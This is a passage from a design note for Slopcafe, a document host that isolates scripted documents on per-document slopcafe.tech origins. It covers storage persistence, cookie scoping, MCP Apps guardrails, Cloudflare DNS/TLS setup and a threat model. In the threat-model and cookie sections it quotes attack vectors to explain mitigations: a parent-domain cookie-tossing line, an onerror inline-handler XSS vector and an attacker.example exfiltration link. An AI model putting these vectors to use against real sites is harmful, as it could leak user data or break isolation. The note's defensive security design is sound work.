   directly at top level (and vice versa). Users should pick one mode
   consistently for a given tool.

### 10.3 Safari (WebKit) eviction & ephemeral third-party behavior

Safari (macOS, iOS, and iPadOS — all iOS browsers use WebKit) applies two
stricter policies beyond standard partitioning:

1. **Framed (third-party) storage is ephemeral across browser restarts:**
   In WebKit, third-party iframe `localStorage` and `IndexedDB` are not only
   partitioned by top-level site — they are also treated as **ephemeral**
   (typically cleared when Safari quits / the browsing session terminates). A
   scripted tool opened framed inside `https://slopcafe.com/d/:id` on Safari can
   save and read state during the active session, **but should not be expected
   to survive quitting and relaunching Safari**.
2. **Top-level (first-party) storage has a 7-day ITP inactivity cap:**
   When opened directly at top level (`https://<docid>.slopcafe.tech/d/:id/raw`),
   the document is first-party and its `localStorage`/`IndexedDB` **survives
   Safari restarts** — subject to WebKit Intelligent Tracking Prevention's
   **7-day cap on script-writable storage**: if the user goes **7 days of active
   Safari use** without direct user interaction (click, tap, or keyboard input)
   on that `<docid>.slopcafe.tech` origin, Safari deletes all script-writable
   storage (`localStorage`, `IndexedDB`, `document.cookie`, caches) for that
   origin. Interacting with the page resets the 7-day clock. *(On iOS/iPadOS,
   sites added to the Home Screen as a PWA maintain an independent interaction
   counter exempt from tab-based ITP eviction while used.)*

### 10.4 Expected UX: framed (`slopcafe.com`) vs. top-level (`<docid>.slopcafe.tech`)

| Dimension | Framed in shell (`https://slopcafe.com/d/:id` or `/s/:slug`) | Top-level standalone (`https://<docid>.slopcafe.tech/d/:id/raw`) |
|---|---|---|
| **URL & chrome** | Friendly/canonical URL, shell header, "Scripted document" badge, Manage link | Unguessable subdomain URL, full viewport, no shell chrome |
| **Security posture** | `sandbox="allow-scripts allow-same-origin"` (iframe + CSP), `connect-src 'none'`, no popups in v1 | Same HTTP CSP `sandbox allow-scripts allow-same-origin`, `connect-src 'none'`, no popups/modals/forms in v1 (§8) |
| **Chrome / Firefox persistence** | **Persists across restarts** in `(slopcafe.com, <docid>.slopcafe.tech)` partition | **Persists across restarts** in first-party `<docid>.slopcafe.tech` bucket |
| **Safari persistence** | **Session/ephemeral** — may clear when Safari quits | **Persists across restarts**, subject to Safari's **7-day ITP inactivity cap** |
| **Storage sharing between modes** | **Separate bucket** from top-level | **Separate bucket** from framed |
| **Private doc reload** | Seamless: reloading `slopcafe.com/d/:id` re-mints `?t=` transparently | `?t=` expires after ~5 min; re-open from `slopcafe.com/d/:id` to mint fresh `?t=` (same origin ⇒ storage survives) |

**UX and authoring recommendations:**

- **Keep top-level `/raw` navigable** (do not gate with `Sec-Fetch-Dest !==
  "iframe"`, decision #5) so Safari users who want persistence across restarts
  have a clean first-party path (and consider an optional "Open standalone" link
  in the shell chrome for scripted docs).
- **Recommend export/import for durable tools:** Even on Chrome/Firefox,
  browser storage is local to one browser profile and can be cleared by the user
  or evicted on Safari after 7 idle days. Authoring guidance for stateful
  scripted tools (`skills/publishing.md` in PR 5) should encourage a simple
  copy/paste JSON export/import control (works locally under `connect-src 'none'`
  with zero network calls).

## 11. Boundaries & surface interactions (cookies, PSL, REST/CORS, MCP, MCP Apps)

### 11.1 Cookies (`Domain=slopcafe.tech`) & the Public Suffix List (PSL)

**App-to-content boundary (hard cross-site isolation):** `.tech` and `.com` are
both ICANN gTLDs on the Public Suffix List, so `slopcafe.tech` and `slopcafe.com`
are distinct registrable domains (cross-site). Neither `awh_session` nor
`awh_csrf` (both host-only, `SameSite=Lax`, set by `src/session.ts`) can reach
any `<docid>.slopcafe.tech` origin, and no cookie set by any document on
`*.slopcafe.tech` can ever reach `slopcafe.com`.

**Parent-domain cookies (`Domain=slopcafe.tech`) — why they are harmless to
Slopcafe's security model:** Because `slopcafe.tech` is a single registrable
domain and is **not** on the Public Suffix List by default, a scripted document
running on `https://<docA>.slopcafe.tech` with `allow-scripts allow-same-origin`
*can* execute:

```js
document.cookie = "k=v; Domain=slopcafe.tech; Path=/; Secure";
```

That parent-domain cookie ("cookie tossing") is visible to `document.cookie` on
sibling subdomains `https://<docB>.slopcafe.tech` (within the same browser
storage partition) and sent by the browser in `Cookie:` headers to
`*.slopcafe.tech`. **This is harmless to Slopcafe's security boundaries for
three independent reasons:**

1. **Zero app-origin reach:** `Domain=slopcafe.tech` can never match
   `slopcafe.com`. Operator sessions, CSRF tokens, OAuth state, and admin routes
   are structurally unreachable.
2. **The content Worker never reads cookies (and never sets them):**
   `contentHandler` is completely cookie-blind — incoming `Cookie` headers on
   `*.slopcafe.tech` are ignored outright and no content route ever emits
   `Set-Cookie`. There is no content-origin session or CSRF cookie to hijack or
   fixate.
3. **Authorization travels outside cookies:** Private documents and historical
   versions are authorized exclusively via the short-lived HMAC capability token
   (`?t=` in the URL, or another non-cookie mechanism if ever changed), never via
   cookies. A tossed `Domain=slopcafe.tech` cookie cannot forge, override, or
   interfere with capability verification.

*Honest residual risks without PSL:* (a) two cooperating scripted documents on
`<docA>.slopcafe.tech` and `<docB>.slopcafe.tech` within the same browser
partition could pass small strings (~4 KiB per cookie) via `Domain=slopcafe.tech`
cookies; (b) a misbehaving document could toss many oversized cookies ("cookie
bombing") causing `431 Request Header Fields Too Large` on requests to sibling
`*.slopcafe.tech` subdomains until the user clears `slopcafe.tech` cookies; and
(c) a document that naively stores state in `document.cookie` instead of
`localStorage`/`IndexedDB` could see a sibling's parent-domain cookie. In SOLO
(single-operator, operator-gated scripts), this residual is small and acceptable
for v1; authoring guidance should direct scripted tools to use
`localStorage`/`IndexedDB` (which **are** strictly origin-isolated even without
PSL) and never rely on `document.cookie`.

**Public Suffix List (PSL) — optional later hardening, NOT required for v1:**
Adding `slopcafe.tech` to the **Private section** of the Public Suffix List
(the same mechanism used by `github.io` and `googleusercontent.com`) instructs
browsers to treat `slopcafe.tech` itself as an effective TLD, making each
`<docid>.slopcafe.tech` its own registrable site (eTLD+1) and causing browsers
to reject `Domain=slopcafe.tech` cookies outright (closing cookie tossing,
cookie bombing, and cross-doc cookie covert channels). It is explicitly **not
required for v1** because:

- **Registration & governance requirements:** PSL Private section submissions
  require **≥2 years remaining on domain registration** (maintained continuously,
  alongside a permanent `_psl` DNS TXT verification record), and PSL maintainers
  evaluate whether the domain serves mutually untrusted third-party subdomains at
  substantial scale (a single-operator personal host may not qualify until
  multi-tenant scale).
- **Slow propagation:** Browsers and libraries bundle static copies of the PSL;
  even after a PR merges, propagation takes weeks to months across the ecosystem
  (and rollbacks are similarly slow).

Treat PSL listing as an optional post-v1 hardening step if Slopcafe ever expands
to multi-tenant hosting or untrusted authors.

### 11.2 Agent & programmatic REST/CORS surfaces

All credentialed machine surfaces stay on `slopcafe.com`, untouched:

- Agent/operator reads: `/d`, `/d/search`, `/d/pack`, `/d/:id/text`,
  `/s/:slug/text`, `/d/:id/source`, `/d/:id/links`, plus Bearer-authenticated
  `GET /d/:id`, `GET /s/:slug`, `GET /d/:id/raw`, and `GET /d/:id/v/:n/raw`
  (including `CORS_ALLOWED_ORIGINS` bearer-only cross-origin access for web
  operator clients like Flutter Web — `src/cors.ts` never emits
  `Access-Control-Allow-Credentials`).
- Write/curation/admin surfaces: `POST /d`, `PUT /d/:id`, `DELETE /d/:id`,
  `PUT /d/:id/{tags,status}`, `/admin/*`, `/d/:id/manage`, `/mcp`.
- App Links / Universal Links (`/.well-known/assetlinks.json`,
  `/.well-known/apple-app-site-association`) stay on `slopcafe.com` (mobile apps
  intercept `/d/…` and `/s/…` links on the app domain, never `*.slopcafe.tech`).
- **Text derivation, FTS5, and Vectorize:** `sanitizer/src/markdown.rs` already
  skips `<script>`, `<style>`, and `<noscript>` subtrees (`"script" | "style" |
  "noscript" => {}`), so `/text`, `read_document format:"markdown"`, FTS5
  search, and Vectorize chunk embeddings will not ingest raw JavaScript source.
  *(Trade-off: scripted versions whose visible content is constructed
  dynamically by JS will produce empty or sparse text in `/text`, FTS5,
  Vectorize, and context packs — see open decision #8.)*
- **Backup & restore (`src/backup.ts`, issue #9):** `POST /admin/restore`
  re-renders every live version's `H` from retained source `S`. Once scripted
  versions exist, `BackupRecordSchema` (`src/contract.ts`) and `src/backup.ts`
  must serialize and replay each **version's** `script_profile` so restore
  re-sanitizes every version through its own matching profile rather than
  silently stripping scripts (or enabling scripts on static versions).
- **Advisories & audit (`src/advisories.ts`, `src/audit.ts`):** `advisories.ts`
  currently reports `<script>` and form/button elements as stripped; scripted
  writes need matching advisory rules. Any operator-gated scripted write or
  profile change should emit an `audit_events` row (never logging capability
  tokens).

### 11.3 MCP & MCP Apps (`docs/design/mcp-apps-design.md`)

All eleven MCP tools (`src/mcp.ts`, `src/mcp-tools/*.ts`, gated via
`src/mcp-toolset.ts`) stay on `slopcafe.com/mcp`, and every `url` returned by
MCP tools (`https://slopcafe.com/d/:id`) stays on the app origin.

**Critical guardrail for `view_document` (MCP Apps, SEP-1865):**
`view_document` (opt-in via `?toolset=full` or `?tools=`, excluded from
`DEFAULT_MCP_TOOLS` since 2026-09-06; post-publish previews on write tools were
withdrawn the same day) delivers sanitized `H` in `structuredContent` to
`src/mcp-app-template.html`. That template runs inside the MCP host's iframe
(with `script-src 'unsafe-inline'` so its own JSON-RPC `postMessage` bridge can
run) and renders `H` in a nested `<iframe id="doc" sandbox="allow-same-origin">`
(no `allow-scripts`), with a **shadow-root degraded fallback** (`#doc-fallback`)
if `srcdoc` fails. As [`mcp-apps-design.md`](mcp-apps-design.md) states, that
fallback's safety rests on **"sanitized H is script-free by construction."**

If a scripted version's stored `H` reaches `view_document`:
- In the nested `srcdoc` iframe (`sandbox="allow-same-origin"`, scripts off),
  scripts will not run anyway, leaving interactive docs broken inline.
- In the shadow-root fallback (`#doc-fallback`, populated via
  `fallbackShadow.innerHTML = html`), `<script>` elements inserted via
  `innerHTML` do **not** execute per HTML5, **but `on*=` inline event handlers**
  (e.g., `<img src=x onerror=…>`, as `src/mcp-app-template.html`'s own comment
  notes) **do** execute inside the template's own context with full access to
  the authenticated `postMessage` bridge (`ui/open-link`, proxied `tools/call`).

That behavior is both a strong reason to **keep `on*=` attributes stripped** in
decision #1 (requiring `<script>` + `addEventListener`) and why **scripted
versions must never reach `#doc-fallback`** (nor rely on MCP Apps to execute
document JS). The `view_document` guardrail lands in **PR 3** (before any door
can write scripted versions in PR 4): when a requested version's profile is
scripted, `view_document` must either (a) return a metadata-only/degraded state
telling the template to render a card with "Open on the web"
(`https://slopcafe.com/d/:id`), or (b) pass the document through the static
sanitizer before emitting it to `view_document` with a banner noting scripts run
on the web.

## 12. wrangler / DNS / TLS (`*.slopcafe.tech` on Cloudflare)

In gitignored `wrangler.toml` (modeled in `wrangler.toml.example`):

```toml
workers_dev = false
preview_urls = false

routes = [
  { pattern = "slopcafe.com",      custom_domain = true },
  { pattern = "*.slopcafe.tech/*", zone_name = "slopcafe.tech" },
]
```

*(Optionally add `{ pattern = "slopcafe.tech/*", zone_name = "slopcafe.tech" }`
or a Cloudflare Redirect Rule at the edge only if bare `slopcafe.tech` should
`302` redirect to `https://slopcafe.com` — decision #7. Leaving bare
`slopcafe.tech` unrouted with no apex DNS record or returning opaque `404` is
the minimal default.)*

Cloudflare mechanics verified against Cloudflare's Workers, DNS, and Universal
SSL documentation:

- **Workers Custom Domains vs. Workers Routes for wildcards (verified):**
  Cloudflare **Workers Custom Domains (`custom_domain = true`) do NOT support
  wildcards (`*`)** — they accept exact hostnames only (such as `slopcafe.com`).
  Wildcard subdomain matching requires a **Workers Route** (`*.slopcafe.tech/*`)
  explicitly bound to the zone via `zone_name = "slopcafe.tech"` (or `zone_id`).
- **Proxied wildcard DNS record required (verified):** Unlike Custom Domains
  (which auto-provision DNS records), a Workers Route requires an existing
  **proxied (orange-cloud)** DNS record in the `slopcafe.tech` Cloudflare zone
  so Cloudflare's edge accepts traffic for arbitrary `<docid>.slopcafe.tech`
  subdomains:
  - **Type:** `AAAA` (or `A`)
  - **Name:** `*`
  - **Target:** `100::` (RFC 6666 discard IPv6 placeholder — standard for
    Workers-only proxied routes; fails cleanly if the route is ever detached)
  - **Proxy status:** **Proxied** (orange cloud) — supported on **all Cloudflare
    plans, including the Free plan**.
- **Wildcard TLS certificate coverage (verified):** Cloudflare's free
  **Universal SSL** automatically provisions an edge certificate covering both
  the zone apex (`slopcafe.tech`) and **first-level wildcards
  (`*.slopcafe.tech`)**. Because every `<docid>.slopcafe.tech` origin is
  strictly a **single first-level subdomain** (one 27-char `[a-z2-7]` label,
  never deeper like `a.b.slopcafe.tech`), **Universal SSL covers all
  per-document origins at zero extra cost — no Advanced Certificate Manager
  (ACM) is needed.**
- **TLS, Always Use HTTPS & HSTS (`includeSubDomains; preload`) on `.tech`:**
  Unlike `.dev` or `.app`, `.tech` is **not** on the browser HSTS preload list,
  and proxied Cloudflare zones answer plain `http://` until switched off (see
  [`../cloudflare-setup.md`](../cloudflare-setup.md)). Because `?t=` capability
  tokens travel in `<docid>.slopcafe.tech` URLs, **SSL/TLS → Edge Certificates →
  Always Use HTTPS** **must** be enabled on the `slopcafe.tech` zone
  independently of `slopcafe.com`, and **HSTS with `includeSubDomains` and
  `preload` eligibility** (`max-age=31536000; includeSubDomains; preload`,
  submitted to the browser HSTS preload list) is **recommended** — note that
  `includeSubDomains` is load-bearing here because every document lives on a
  subdomain of `slopcafe.tech`.
- **Unverified / live-staging checks required before production:** End-to-end
  behavior on the live `slopcafe.tech` Cloudflare zone — specifically Universal
  SSL issuance for `*.slopcafe.tech`, Always Use HTTPS + HSTS response headers
  on wildcard Workers Route responses (and whether bare apex needs a proxied
  record to satisfy HSTS preload submission requirements), and zone-level WAF /
  rate-limiting interaction with `*.slopcafe.tech/*` — is **unverified live**
  until staging deployment (no DNS or Wrangler changes in this design PR) and
  must be checked during PR 2 / PR 4 staging verification.
- **Single canonical app origin (`www`):** `frame-ancestors https://slopcafe.com`
  matches one exact origin. If `www.slopcafe.com` is also hosted, redirect it
  to `https://slopcafe.com` at Cloudflare's edge rather than serving shells on
  `www`, or `frame-ancestors` will refuse to embed `<docid>.slopcafe.tech`
  inside `www.slopcafe.com`.
- **Separate Cloudflare zone controls & retiring `workers.dev` / preview URLs:**
  `slopcafe.tech` is its own Cloudflare zone, so WAF, rate-limiting, and TLS
  settings do not inherit from `slopcafe.com` — provision WAF/rate-limit rules
  on `slopcafe.tech` explicitly (open decision #11). `wrangler.toml.example`
  ships `workers_dev = true` for zero-DNS onboarding; production multi-origin
  deploys **must** set both `workers_dev = false` and `preview_urls = false` so
  `*.workers.dev` and Worker preview URLs cannot act as unprotected hosts,
  backed by `withContentOrigin`'s fail-closed host check (§4).
- **Local dev & staging:** `wrangler dev` cannot bind real custom domains;
  exercise per-document origins locally using `APP_ORIGIN =
  "http://127.0.0.1:8787"` and `CONTENT_ORIGIN = "http://localhost:8787"`, which
  generates per-document origins `http://<docid>.localhost:8787`. Per RFC 6761,
  modern browsers resolve `*.localhost` to loopback with **zero `/etc/hosts`
  edits**, treat `127.0.0.1` vs `*.localhost` as cross-site, and treat
  `<docA>.localhost:8787` vs `<docB>.localhost:8787` as distinct origins with
  independent `localStorage`/`IndexedDB`! E2E `curl` scripts can also send
  explicit `Host: <docid>.slopcafe.tech` headers against `wrangler dev`. Verify
  real HTTPS + wildcard TLS + Safari storage behavior on staging before enabling
  rung 3 in production.

## 13. Seams summary (files this touches when built)

- `src/env.ts` + `wrangler.toml.example` (and local `wrangler.toml`) —
  `APP_ORIGIN`, `CONTENT_ORIGIN`, `ALLOW_DOCUMENT_SCRIPTS`, `CAP_EPOCH` vars,
  plus commented wildcard Workers Route example (`*.slopcafe.tech/*`,
  `zone_name = "slopcafe.tech"`).
- `src/content-origin.ts` (new, pure leaf) — single-reader config helpers
  (`appOrigin`, `contentOrigin`, `allowDocumentScripts`, `capEpoch`), config
  ladder enforcement, DNS-label bijection (`encodeDocOriginLabel`,
  `decodeDocOriginLabel`), `docOrigin(env, publicId)`, `parseContentHost(host,
  env)`, and URL builders (`rawSrc`, `versionRawSrc`).
- `src/content-cap.ts` (new, pure leaf) — `mintContentCap` / `verifyContentCap`
  reusing `hmacSha256Hex` + `timingSafeEqual` from `src/auth.ts`, unit-tested
  like `src/conditional.ts` and `src/session.ts`.
- `src/index.ts` — outermost `withContentOrigin` wrapper outside `wrapWithOAuth`
  and `withCors` (sharing `withHeadSupport` on the content branch),
  exact-matching `APP_ORIGIN` host, strictly matching `<docid>.slopcafe.tech`
  with canonical decode to `hostPublicId`, and returning opaque `404` for bare
  `slopcafe.tech` and all unknown hosts, plus non-secret content-origin
  diagnostics in `/healthz`.
- `src/serve-policy.ts` — parameterized CSP/sandbox builders
  (`shellCsp(env, publicId)` emitting exact `frame-src https://<docid>.slopcafe.tech`,
  `rawCsp(env, { scripted })` emitting HTTP CSP `sandbox` on every
  content-origin `/raw` response — `sandbox allow-scripts allow-same-origin`
  for scripted, `sandbox allow-popups allow-popups-to-escape-sandbox` for
  static — plus `script-src`, explicit `connect-src 'none'`, `webrtc 'block'`,
  and `data:`-only `img-src`/`font-src` on scripted versions;
  `iframeSandbox({ scripted })` returning `"allow-scripts allow-same-origin"`
  for scripted and static `SANDBOX` for static), and
  `Cross-Origin-Opener-Policy: same-origin` for app-origin HTML, keeping static
  defaults byte-identical when `CONTENT_ORIGIN` is unset.
- `src/serve-shell.ts` — update all shells (`serveHomepage`, `serveShell`,
  `serveVersionShell`, `renderShell`) to read the **served version's** script
  profile, emit exact per-doc `SHELL_CSP`, COOP, per-document content-origin
  iframe `src` (`https://<docid>.slopcafe.tech/d/:id/raw` with minted capability
  token for private docs and all historical versions), per-version `sandbox`
  attribute, and the visible "Scripted document" chrome marker (plus optional
  "Open standalone" link per decision #5).
- `src/serve.ts` — update `serveBySlug` shell iframe `src` + per-version
  profile; add content-branch `serveContentRaw` / `serveContentVersionRaw`
  (enforcing `id === hostPublicId` before D1, `SERVED_VER_SQL`, capability-token
  verification serving exact version `v`, HTTP CSP `sandbox` header,
  `If-None-Match` after gate, and Markdown theme prefix) and syntactic `302`
  redirects for `/s/*`, `/docs*`, and `/d/*` not ending in `/raw`; restrict
  app-origin `/raw` in multi-origin mode to Bearer-authenticated API reads only.
- `migrations/0022_…sql`, `sanitizer/src/lib.rs`, `src/sanitizer.ts`,
  `src/advisories.ts`, `src/document-write.ts`, `src/contract.ts`,
  `src/backup.ts`, `src/audit.ts`, `src/mcp-tools/view-document.ts`,
  `src/mcp-app-template.html`, `openapi.json` — per-version
  `versions.script_profile`, scripted sanitizer profile (`sanitize_scripted`)
  with its own version stamp (leaving static `sanitizer_version()` untouched),
  profile in `updateDocumentCore`'s no-op collapse key, advisories, per-version
  backup/restore preservation, audit events, and the MCP Apps `view_document`
  guardrail (landed in PR 3 before any door can write scripted versions).
- `src/admin-documents.ts`, `src/manage.ts`, `src/login.ts`, `src/authorize.ts`,
  `src/console.ts`, `src/mcp-tools/*` — opt-in write controls (per Kyle's
  authority decision) and `Cross-Origin-Opener-Policy: same-origin` on
  app-origin HTML pages.
- Docs sync at build time: `docs/security-model.md`, `docs/http-api.md`,
  `docs/cloudflare-setup.md`, `docs/agent-setup-runbook.md`,
  `docs/feature-roadmap.md`, `skills/publishing.md`, SOLO spec §0/§5/§7,
  `CLAUDE.md`, `README.md`, this note's status flip, and `npm run build:docs`.

## 14. Threat model

- **Why `allow-scripts allow-same-origin` is NOT a sandbox escape here.**
  An embedded document can strip its own `<iframe sandbox>` attribute only if it
  is same-origin with its parent page (`window.frameElement` /
  `window.parent.document`). Because `<docid>.slopcafe.tech` is a different
  registrable domain from `slopcafe.com`, the Same-Origin Policy blocks parent
  access unconditionally; because `<docid>` is unique to that document (and
  enforced via `id === hostPublicId`), no sibling document shares the origin;
  and because `slopcafe.tech` holds no app cookies, there are no app credentials
  to steal. Single-domain mode refuses `ALLOW_DOCUMENT_SCRIPTS` outright (§5).
- **Cross-document origin binding (`hostPublicId === pathId`).** Every content
  `/raw` request validates that the decoded host label matches `:id` in the path
  (and `token.d` on private/historical reads) **before touching D1**. Document
  A's origin can never serve Document B's bytes, preventing origin-confusion
  attacks on `localStorage`/`IndexedDB`.
- **Top-level `/raw` isolation & sandbox preservation.** `frame-ancestors` does
  not stop top-level navigation to `https://<docid>.slopcafe.tech/d/:id/raw`.
  Per-document origins already isolate Document A from Document B at top level,
  **and** every content-origin `/raw` response emits an HTTP CSP `sandbox`
  directive (`sandbox allow-scripts allow-same-origin` for scripted versions;
  `sandbox allow-popups allow-popups-to-escape-sandbox` for static versions),
  ensuring top-level scripted tabs still cannot spawn popups, show modals,
  submit forms, or trigger downloads — and top-level static tabs remain
  opaque-origin and scriptless (§8).
- **Parent-domain cookies (`Domain=slopcafe.tech`).** A scripted document can
  set a cookie scoped to `Domain=slopcafe.tech`, which cannot reach
  `slopcafe.com`, is ignored by the stateless content Worker (no `Cookie` reads,
  no `Set-Cookie`), and cannot affect URL capability tokens (§11.1). Residual
  sibling-subdomain cookie tossing / cookie bombing (`431`) is accepted for SOLO
  v1 and closable later via optional PSL listing.
- **Capability-URL exposure.** The `?t=` token is a bearer capability for its
  TTL (~5 min) — anyone who obtains it reads that exact doc-version on that
  document's origin until it expires. Bounded by the short TTL,
  `Referrer-Policy: no-referrer` (no referer leak), `Always Use HTTPS` +
  recommended HSTS `includeSubDomains; preload` on `slopcafe.tech` (no cleartext
  transit), and in framed mode the token living in an iframe `src` rather than
  the address bar (opening a private doc top-level puts `?t=` in browser history
  for its ~5 min TTL, §6).
  *Operational caveat:* if Cloudflare Workers Logs (`[observability]`,
  `wrangler.toml.example`) are enabled, Cloudflare automatically logs the
  request line including query strings (`?t=…`) inside the operator's own
  Cloudflare account; never add application-level `console.log` calls that echo
  request URLs or tokens.
- **Unknown-host fail-closed.** In multi-origin mode, `withContentOrigin`
  exact-matches `APP_ORIGIN` host, strictly matches canonical
  `<docid>.slopcafe.tech`, and returns opaque `404` for everything else —
  including bare `slopcafe.tech` (unless optionally redirected), multi-level
  subdomains, `*.workers.dev`, and preview URLs — backed by `workers_dev =
  false` and `preview_urls = false`.
- **Revocation still gates.** Both `/d/:id/raw` and `/d/:id/v/:n/raw` on the
  content branch check D1 existence + `revoked_at IS NULL` before serving bytes
  (§6), so a revoke kills a leaked token immediately — the token authorizes
  *visibility/history*, never *existence*.
- **Publication boundary (#43) still holds.** Public `/d/:id/raw` on
  `<docid>.slopcafe.tech` resolves through `SERVED_VER_SQL` (`published_ver`)
  and ignores `?t=`; `/d/:id/v/:n/raw` always requires an operator-minted
  `"version"` token even for public documents. An agent write to a public
  document still cannot reach anonymous readers without operator promotion.
- **No existence oracle.** Every failure on `<docid>.slopcafe.tech` (invalid
  label, host/path mismatch, missing doc, revoked doc, absent version row, no
  token, bad/expired/wrong-doc/wrong-scope token) returns the same opaque `404`.
  `If-None-Match` → `304` runs strictly *after* the gate.
- **No OAuth/API/CORS surface on `*.slopcafe.tech`.** Because
  `withContentOrigin` sits outside `wrapWithOAuth` and `withCors`, content
  origins expose zero OAuth endpoints, zero MCP routes, and zero CORS
  preflights.
- **MCP Apps bridge isolation.** Scripted versions never reach
  `src/mcp-app-template.html`'s shadow-root fallback (`#doc-fallback`), and the
  guardrail lands in PR 3 before any door can write scripted versions (plus
  keeping `on*=` stripped in decision #1 removes the `innerHTML` execution
  vector outright).
- **What the isolation buys.** A scripted version on `<docid>.slopcafe.tech`
  runs in its own unique per-document origin on a distinct registrable domain,
  with its own private `localStorage`/`IndexedDB`, no app cookies, no app DOM,
  no sibling-document storage or DOM access, no `fetch`/XHR/`WebSocket`/
  `EventSource`/`sendBeacon` under `connect-src 'none'`, no subresource loads
  from `<docid>.slopcafe.tech` (`img-src data:; font-src data:`), no popups/
  modals/forms in v1, and no sandbox break-out.
- **Residual exfiltration & phishing channels on scripted docs.**
  `connect-src 'none'` does **not** mean "zero exfiltration":
  1. *WebRTC (STUN/DNS):* `connect-src 'none'` does not govern WebRTC;
     `webrtc 'block'` closes it in supporting engines, leaving residual
     STUN/DNS exposure on browsers that do not enforce `webrtc 'block'`.
  2. *Popups / `window.open`:* closed in v1 by omitting `allow-popups` and
     `allow-popups-to-escape-sandbox` on scripted frames (`sandbox="allow-scripts
     allow-same-origin"` only). If ever re-enabled, a script's `window.open()`
     retains a handle to an unsandboxed popup and can both exfiltrate data in
     the URL and re-navigate the popup to a phishing target.
  3. *User-clicked or copied script-built links:* a script can dynamically
     build `<a href="https://attacker.example/?d=…">`; even without popups, a
     user who middle-clicks, Cmd/Ctrl-clicks, or copies and opens that link
     carries the URL payload out.
  4. *Self-token visibility (`location.href`):* a script running in
     `/d/:id/raw?t=<token>` can read its own `?t=` query parameter from
     `location.href`. That grants nothing beyond the doc-version it is already
     executing inside (for its ~5 min TTL), and requires one of the channels
     above to leave the frame.
  5. *UI spoofing under the app address bar:* a scripted doc renders inside the
     `slopcafe.com` shell; mitigated by the visible "Scripted document" shell
     marker, no popups in v1, and `Cross-Origin-Opener-Policy: same-origin` on
     app-origin HTML pages.
  6. *Cross-doc `Domain=slopcafe.tech` cookie channel (pre-PSL):* documented in
     §11.1; closable later via optional PSL listing.
- **What it does not buy.** Browser 0-days in the sandbox/CSP implementation
  remain out of scope (same non-guarantee as [`../security-model.md`](../security-model.md)).
  Per-document origins on a separate registrable domain are defense-in-depth on
  top of the sandbox, not a replacement.

## 15. Single-domain degradation (the default)

With `CONTENT_ORIGIN` unset every branch above collapses: `withContentOrigin` is
a pass-through, `rawSrc` returns the same-origin path, both CSP framing
directives stay `'self'`, `SANDBOX` and `RAW_CSP` stay byte-identical to today,
no token is ever minted or checked, and `ALLOW_DOCUMENT_SCRIPTS` is refused. A
deployer who never wants JS never touches wildcard DNS or any of this — that is
the §3 constraint #1 guarantee.

## 16. Relationship to issue #26 and the specs

- **Issue #26 (FE/BE split).** Complementary, not the same work. #26 makes
  **plane 4** (operator/brand UI) optional/forkable; this note relocates
  **plane 2**'s browser bytes to `<docid>.slopcafe.tech` and keeps them
  authoritative. The shared discipline is the three-plane taxonomy: never let
  "frontend" leak into the content byte path.
- **PLATFORM-v2 spec §7.1 ([`agent-knowledge-host-spec-PLATFORM-v2.md`](agent-knowledge-host-spec-PLATFORM-v2.md)).**
  This plan **adopts** PLATFORM-v2 §7.1's per-document origin architecture
  (`<docid>.<content-domain>` on a separate registrable domain, wildcard DNS +
  wildcard TLS, never per-project). PLATFORM-v2 remains frozen as historical
  lineage — §7.1 agrees with this plan and is cross-referenced rather than
  edited. Two concrete SOLO refinements sit on top of PLATFORM-v2 §7:
  1. *DNS-label bijection:* PLATFORM-v2 uses lowercase UUIDs as `docid`; SOLO's
     existing `public_id` is case-sensitive 22-char base64url, so SOLO encodes
     it losslessly to a 27-char lowercase base32 label (`[a-z2-7]{27}`, §4.1).
  2. *Scripted sandbox (`allow-same-origin`):* PLATFORM-v2 §7.2's Phase-2 draft
     omitted `allow-same-origin` (forcing opaque origins with no `localStorage`).
     SOLO intentionally grants `sandbox="allow-scripts allow-same-origin"` on
     `<docid>.slopcafe.tech` so stateful scripted tools (e.g., calculators) can
     persist per-document `localStorage`/`IndexedDB` safely across the
     cross-site boundary (§9–§10).
- **SOLO spec §0/§5/§7 ([`agent-knowledge-host-spec-SOLO-v1.md`](agent-knowledge-host-spec-SOLO-v1.md)).**
  When this feature ships (PR 5), SOLO spec §0, §5, and §7 will be updated from
  "single separate content domain … no per-document origin" to as-built
  per-document origins (`<docid>.slopcafe.tech`). Until then the spec's
  current-build sentences stay accurate (same-origin under sandbox+CSP is the
  load-bearing wall today).

## 17. Deferred / open questions

*(See also "Decided vs. open decisions for Kyle" in Status 2026-12 for the
remaining choices before implementation slices begin.)*

- **Sanitizer/authoring layer for scripts (issue #3).** This note is the
  *origin/serving* half. Defining the scripted sanitizer profile
  (`sanitize_scripted` — `<script>` rules, interactive form/canvas/dialog tags,
  keeping `on*=` stripped) is the companion design that this one unblocks.
- **Per-version profile shape & opt-in authority.** Storing the profile on
  `versions` (`versions.script_profile`, recommended in §9) and gating scripted
  writes as operator-only in v1 (recommended in open decision #3) — confirm
  alongside the authoring design.
- **Public Suffix List (PSL) listing for `slopcafe.tech`.** Optional post-v1
  hardening to prevent sibling `Domain=slopcafe.tech` cookie tossing (§11.1);
  not required for v1 due to the ≥2-year registration requirement, scale
  criteria, and slow propagation.
- **Token TTL / re-mint UX.** If long-lived open shells with stale iframes
  (or standalone private tabs hitting the ~5 min TTL) prove annoying, a tiny
  same-origin re-mint endpoint (app origin, cookie-gated) could refresh the
  token without a full shell reload. Not needed for v1 of the feature.
- **Curated font library interaction (`font-support-design.md`).** If
  self-hosted `/fonts/*` ships alongside multi-origin mode, expose those static
  font routes on a dedicated static host (or on content origins) and explicitly
  allowlist that origin in `font-src`.
- **Two-Worker split.** Only if code blast-radius isolation on
  `*.slopcafe.tech` is later judged worth the duplicated bindings + deploy
  coordination (§4).
